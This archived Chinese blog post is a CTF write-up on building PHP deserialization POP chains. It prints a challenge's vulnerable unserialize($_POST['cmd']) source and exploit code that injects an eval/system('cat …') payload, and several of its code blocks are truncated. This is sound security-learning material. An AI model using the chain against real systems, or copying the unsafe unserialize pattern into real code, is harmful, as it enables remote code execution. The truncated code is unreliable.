---
title: 【WEB】POP链的构造
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2022/04/%E3%80%90web%E3%80%91pop%E9%93%BE%E7%9A%84%E6%9E%84%E9%80%A0
published_at: '2022-04-05'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- POP
- Web
summary: 序列化与反序列化 序列化是为了方便于数据的传输，将对象转换为字节流，载入网络/磁盘IO流中，可以通过对应方法将…
license: 版权归原作者所有
content_hash: sha256:c3b635cfe00a784c6d8e8a1b67dba099febaa9e313cb9f8d694afe78e5493e8e
---

> **原文标题**：【WEB】POP链的构造
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2022/04/%E3%80%90web%E3%80%91pop%E9%93%BE%E7%9A%84%E6%9E%84%E9%80%A0>
> **发布日期**：2022-04-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 序列化与反序列化

序列化是为了方便于数据的传输，将对象转换为字节流，载入网络/磁盘IO流中，可以通过对应方法将其还原出来。

### 序列化与编码的区别

> 对象===【序列化】==>消息===【编码】==>字节流

总结来说就是，先把**对象**拆开变成一串可以还原成**原对象**的字符串，再通过特定编码，变为网络传输的字节流

### PHP中的魔术方法

```php
__sleep() //使用serialize时触发
__wakeup() //执行unserialize()时，先会调用这个函数
__construct() //对象创建时触发
__destruct() //对象被销毁时触发
__call() //在对象上下文中调用不可访问的方法时触发
__callStatic() //在静态上下文中调用不可访问的方法时触发
__get() //用于从不可访问的属性读取数据
__set() //用于将数据写入不可访问的属性
__isset() //在不可访问的属性上调用isset()或empty()触发
__unset() //在不可访问的属性上使用unset()时触发
__toString() //把类当作字符串使用时触发
__invoke() //当脚本尝试将对象调用为函数时触发
__set_state()//调用var_export()导出类时，此静态方法会被调用。
__clone()//当对象复制完成时调用
__autoload()//尝试加载未定义的类
__debugInfo()//打印所需调试信息
```

### 题目参考

[2022DASCTF X SU 三月春季挑战赛](/2022/04/2022dasctf-x-su-%E4%B8%89%E6%9C%88%E6%98%A5%E5%AD%A3%E6%8C%91%E6%88%98%E8%B5%9B/)
源码

```php
v1($this->v2);
    }
    public function __invoke()
    {
        $this->v1->world();
    }
}
class fin
{
    public $f1;
    public function __destruct()
    {
        echo $this->f1 . '114514';
    }
    public function run()
    {
        ($this->f1)();
    }
    public function __call($a, $b)
    {
        echo $this->f1->get_flag();
    }
}
class what
{
    public $a;
    public function __toString()
    {
        $this->a->run();
        return 'hello';
    }
}
class mix
{
    public $m1;
    public function run()
    {
        ($this->m1)();
    }
    public function get_flag()
    {
        eval('#' . $this->m1);
    }
}
if (isset($_POST['cmd'])) {
    unserialize($_POST['cmd']);
} else {
    highlight_file(__FILE__);
}
```

具体POP链如下

```
fin->(调用destruct)->what->(调用tostring）->fin->(调用run)->crow->(调用invoke)->fin->(调用call)->mix->(getflag)
```

具体利用方法

```php
a = new fin();
    }
}
class mix{
    public $m1;
    public function __construct(){
        $this->m1 = "?>=system('cat H0mvz850F.php');";
    }
    public function get_flag()
    {
        eval('#' . $this->m1);
    }
}
class fin{
    public $f1;
    public function __construct(){
        $this->f1 = array(new mix(), 'get_flag');
    }
}
$a = new fin();
$a->f1 = new what();
echo urlencode(serialize($a));
```

实际POST后运行的为
如果本来类里面没有的，外面再次定义的话就是新增一个类函数

```php
v1($this->v2);
    }
    public function __invoke()
    {
        $this->v1->world();
    }
}
class fin
{
    public $f1;//好像这个f1少了个赋值
    public function __destruct()
    {
        echo $this->f1 . '114514';
    }
    public function run()
    {
        ($this->f1)();
    }
    public function __call($a, $b)
    {
        echo $this->f1->get_flag();
    }
    public function __construct(){
        $this->f1 = array(new mix(), 'get_flag');
    }
}
class what
{
    public $a;
    public function __construct(){
        $this->a = new fin();
    }
    public function __toString()
    {
        $this->a->run();
        return 'hello';
    }
}
class mix
{
    public $m1;
    public function run()
    {
        ($this->m1)();
    }
    public function get_flag()
    {
        eval('#' . $this->m1);
    }
    public function __construct(){
        $this->m1 = "?>=system('cat H0mvz850F.php');";
    }
}
$a = new fin();
$a->f1 = new what();
echo urlencode(serialize($a));
?>
```

这样下来就可以完成POP链利用了

#### 参考文章

[POP链的构造](https://blog.csdn.net/weixin_45645113/article/details/105309695)
